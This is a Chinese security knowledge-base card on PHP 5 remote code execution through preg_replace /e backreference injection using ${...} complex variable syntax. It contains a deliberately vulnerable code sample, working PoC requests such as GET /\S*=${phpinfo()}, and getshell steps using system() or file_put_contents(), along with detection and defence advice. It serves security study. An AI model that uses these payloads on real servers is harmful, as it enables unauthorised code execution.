---
id: web-php-rce-preg-replace-e-backreference-strtolower-doublequote-complex-syntax
title: preg_replace /e 固定替换串 strtolower("\\1") 的反向引用注入：subject 匹配文本回填进双引号字面量，借 ${phpinfo()} 复杂变量语法执行代码（GET 参数名点号被转下划线，pattern 改用 \S*）
type: scenario
domain: web
path: web/php/rce
technique: preg-replace-e-backreference-template-doublequote-complex-syntax-rce
tags:
- php
- preg-replace
- e-modifier
- backreference
- complex-variable-syntax
- string-interpolation
- code-execution
- rce
- php5
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1443
  verified_at: '2026-12-20T22:31:16+08:00'
  notes: 已对照原文与图01/02核对：complexStrtolower($regex,$value) 用 preg_replace("/(".$regex.")/ei","strtolower(\"\\1\")",$value)，foreach($_GET) 参数名作 pattern、值作 subject；图02 显示 \S*=${phpinfo()} 触发 Deprecated 提示并回显 PHP Version 5.6.27，与原文字面一致；官方 ?.*=${${phpinfo()}} 因参数名点号被转下划线失效的说明一致。原文 CmsEasy 5.5 实例已由既有 verified 卡 web-php-rce-cmseasy-getform-template-placeholder-eval 覆盖，skipped 成立；文末两道 eval 练习无解法，skipped 成立。无受影响版本表述故未设 affected_versions（PHP 5.6.27 为实验环境）。
url: /docs/web/php/rce/web-php-rce-preg-replace-e-backreference-strtolower-doublequote-complex-syntax/
draft: false
kb_aliases:
- preg_replace /e 反向引用注入
- strtolower("\1") 代码执行
- complexStrtolower
- \S*=${phpinfo()}
- ${phpinfo()} 复杂变量语法
- preg_replace e 固定替换串注入
- GET 参数名点号转下划线 pattern
- 反向引用 \1 回填 eval 替换串
---

## 一句话结论

当 `preg_replace('/('.$regex.')/ei', 'strtolower("\\1")', $value)` 这类代码使用 `/e` 修正符、且固定替换串里含反向引用 `\1` 并放在 PHP 双引号字符串字面量内时，`\1` 会被 `$value`（subject）的匹配文本回填，随后整条替换串作为 PHP 代码求值；只要攻击者能控制 subject（或 pattern），把匹配文本写成 `${phpinfo()}`（PHP 双引号字符串的 `${...}` 复杂变量语法），替换串求值成 `strtolower("${phpinfo()}")` 时就会执行括号内表达式 → 任意代码执行。实战注意：pattern 来自 GET 参数名（`foreach ($_GET as $regex => $value)`）时，PHP 会把传入参数名里的点和空格转成下划线，常见写法 `?.*={${phpinfo()}}` 的 `.*` 变成 `_*` 而失效，需要改用不含点号的 pattern（如 `\S*`）配 `${phpinfo()}` 作值。

## 原理

- **`/e` 修饰符语义**：PHP 5.x 的 `preg_replace` 支持 `e`（PREG_REPLACE_EVAL）修正符，匹配成功后把替换串当作 PHP 代码求值，用求值结果替换匹配文本。PHP 5.5 起废弃并报 Deprecated，PHP 7.0 移除。原文环境为 PHP 5.6.x（截图 `PHP Version 5.6.27`）。
- **固定替换串里也有注入面（反向引用 `\1`）**：替换串 `'strtolower("\\1")'`（PHP 单引号字面量，实际字符串是 `strtolower("\1")`）在 `/e` 求值前，`\1` 会先被替换成第 1 个捕获组的内容——即 subject `$value` 中匹配到的文本。于是攻击者可控的匹配文本被原样搬进了待求值的 PHP 源码 `strtolower("...")` 的**双引号字符串字面量**内部。这与「replacement 直接是用户输入」的 /e 题不同：这里替换串固定，靠反引用把可控文本灌进求值上下文。
- **双引号字符串里的 `${...}` 复杂语法**：PHP 双引号字符串中的 `${expr}` 是复杂（花括号）变量语法，花括号内是表达式：先求值（可调用函数），再把返回值当变量名去取变量。`"${phpinfo()}"` 会真的执行 `phpinfo()`（返回值 TRUE 被当作变量名）。放到本链里，求值的 `strtolower("\1")` 经反引用回填后变成 `strtolower("${phpinfo()}")`，phpinfo 即被执行。原文截图的调用栈显示 `preg_replace('/(\S*)/ei', 'strtolower("\1")', '${phpinfo()}')` 执行后输出 PHP Version 5.6.27 信息页。
- **两个参数的分工**：示例代码 `function complexStrtolower($regex, $value){ return preg_replace('/(' . $regex . ')/ei', 'strtolower("\\1")', $value); }` 与 `foreach ($_GET as $regex => $value)` 把**GET 参数名**当 pattern（`$regex`，拼进 `'/(...) /ei'` 的分组内）、**GET 参数值**当 subject（`$value`）。因此 pattern 也要由攻击者用参数名拼出来：参数名需构成一个合法的、能命中参数值的正则片段；value 则是含 `${...}` 的字符串。
- **PHP 参数名规范化坑**：PHP 解析 GET/POST 时会把传入变量名中的点 `.` 和空格转成下划线 `_`（`[` 另起数组）。因此广为流传的官方思路 `?.*={${phpinfo()}}` 实际到 PHP 里参数名是 `_*`，拼出的 pattern 变成 `/(_*)/ei`，无法按预期匹配；可用 `\S*` 作参数名（不含 `.`/空格/分隔符 `/`，PHP 不改写反斜杠），值 `${phpinfo()}` 整体被 `\S*` 贪婪匹配为 `\1`。

## 触发条件

- PHP 5.x（`/e` 修正符可用；5.5+ 有 Deprecated 提示但不影响执行）。
- 代码中 `preg_replace` 的 pattern 带 `e` 修正符，替换串含反向引用（`\1`/`$1`）且位于双引号字符串字面量内（如 `'strtolower("\\1")'`）。
- 攻击者可控 subject（`$value` 来自 GET/POST 等），或同时可控 pattern（`$regex` 来自请求参数名等）。
- pattern 能匹配 subject；pattern 中不能出现分隔符 `/`（除非转义），subject 中 `${...}` 的写法要落在匹配文本内。

## 利用步骤

1. 读源码，找 `preg_replace('/(' . $var . ')/ei', 'strtolower("\\1")', $value)` 形态：pattern 带 `e`，替换串含 `\1`，`$var`/`$value` 来自 `$_GET`/`$_POST`（如 `foreach ($_GET as $regex => $value)` 把参数名当 pattern）。
2. 确认 pattern 由**参数名**提供：参数名不能带 `.`（会被转 `_`）、不能带 `/`（正则分隔符）、不能带空格（同样转 `_`），选只含非空白字符的 pattern 如 `\S*`。
3. 参数值写 `${phpinfo()}`：`\S*` 贪婪匹配整个值作为 `\1`，进入替换串 `strtolower("\1")` → `strtolower("${phpinfo()}")`。
4. 发出请求 `GET /\S*=${phpinfo()}`：匹配成功后 `/e` 求值替换串，`${phpinfo()}` 内含函数调用被执行，页面回显 phpinfo。
5. 换成任意表达式（如 `${file_put_contents(...)}`、`${system(...)}` 等）即可写文件/执行命令 getshell。
6. 若官方写法 `?.*={${phpinfo()}}` 不成功，先怀疑参数名被改写（`.*` → `_*`）或 `{...}` 未被 pattern 完整匹配，按第 2 步选择无点号的 pattern。

## PoC

```text
# 目标代码形态（pattern 取 GET 参数名，subject 取参数值；replacement 固定）
header("Content-Type: text/plain");
function complexStrtolower($regex, $value) {
    return preg_replace('/(' . $regex . ')/ei', 'strtolower("\\1")', $value);
}
foreach ($_GET as $regex => $value) {
    echo complexStrtolower($regex, $value) . "\n";
}

# 无效：参数名中的 . 被 PHP 转成 _，pattern 变为 (_*)
GET /?.*={${phpinfo()}}

# 有效：参数名 \S*（无点号/空格/斜杠），值 ${phpinfo()}
GET /\S*=${phpinfo()}
→ preg_replace('/(\S*)/ei', 'strtolower("\1")', '${phpinfo()}')
→ 求值 strtolower("${phpinfo()}")，输出 PHP 5.6.x phpinfo 页面
```

## 变体与关联

- 同 `/e` 家族：[[web-php-rce-preg-replace-e-modifier-case-insensitive-blacklist-bypass]]（replacement 直接来自用户 POST）、[[web-php-rce-cmseasy-getform-template-placeholder-eval]]（同文实例：CmsEasy 5.5 getform 的 `/\{\?([^}]+)\}/e` + `eval('return $1;')`，`catid` 提供 subject）、[[web-php-rce-phpmyadmin-cve-2016-5734-find-replace-preg-replace-e]]（find 拼进 pattern + `%00` 截出 `/e`）、[[web-php-rce-discuz-globals-cookie-overwrite-preg-replace-e]]、[[web-php-rce-ecshop-referer-insert-ads-position-style-preg-replace-e-getshell]]。
- 双引号字符串 `${...}` 复杂变量语法本身：[[web-php-rce-eval-complex-variable-syntax-addslashes-regex-bypass]]。
- 替换串反向引用（无 `/e`，靠 `$1` 闭合引号写配置）：[[web-php-rce-preg-replace-replacement-backreference-config-inject]]。
- 变体：替换串若写成 `"\\1"`（外层无双引号字面量），匹配文本直接就是待求值代码，不需要 `${...}`；pattern 固定而只有 subject 可控时，只需让 subject 含能命中 pattern 的 `${...}` 片段；pattern 由参数名可控时，除 `\S*` 外也可用 `\S+`、`[^!]*` 等不含 `.`/空格/`/` 的写法。
- 边界：PHP 7.0+ 已移除 `/e`，失效；pattern 与 subject 不匹配则不发生求值；`\S*` 只匹配非空白字符，值中带空格时只取前段；值长度/URL 编码、WAF 对 `${` 的拦截都会影响可用性。

## 检测与防御

- 检测：源码搜索 `preg_replace` 且修正符含 `e`、替换串内含 `\1`/`$1`；请求参数名出现 `\S*`、含 `\` 或正则元字符等非常规标识符；参数值出现 `${`、`{$` 等双引号插值特征；响应中出现 phpinfo/异常输出。
- 防御：升级 PHP 7+ 移除 `/e`（或改 `preg_replace_callback` 显式回调）；不要把请求参数名/值拼进 pattern 或 replacement；替换串中不要对含反向引用的字符串再求值；对参数名/参数值做白名单校验，正则元字符 `preg_quote` 转义；WAF 规则拦截 `${`/`{${` 并限制可疑参数名。
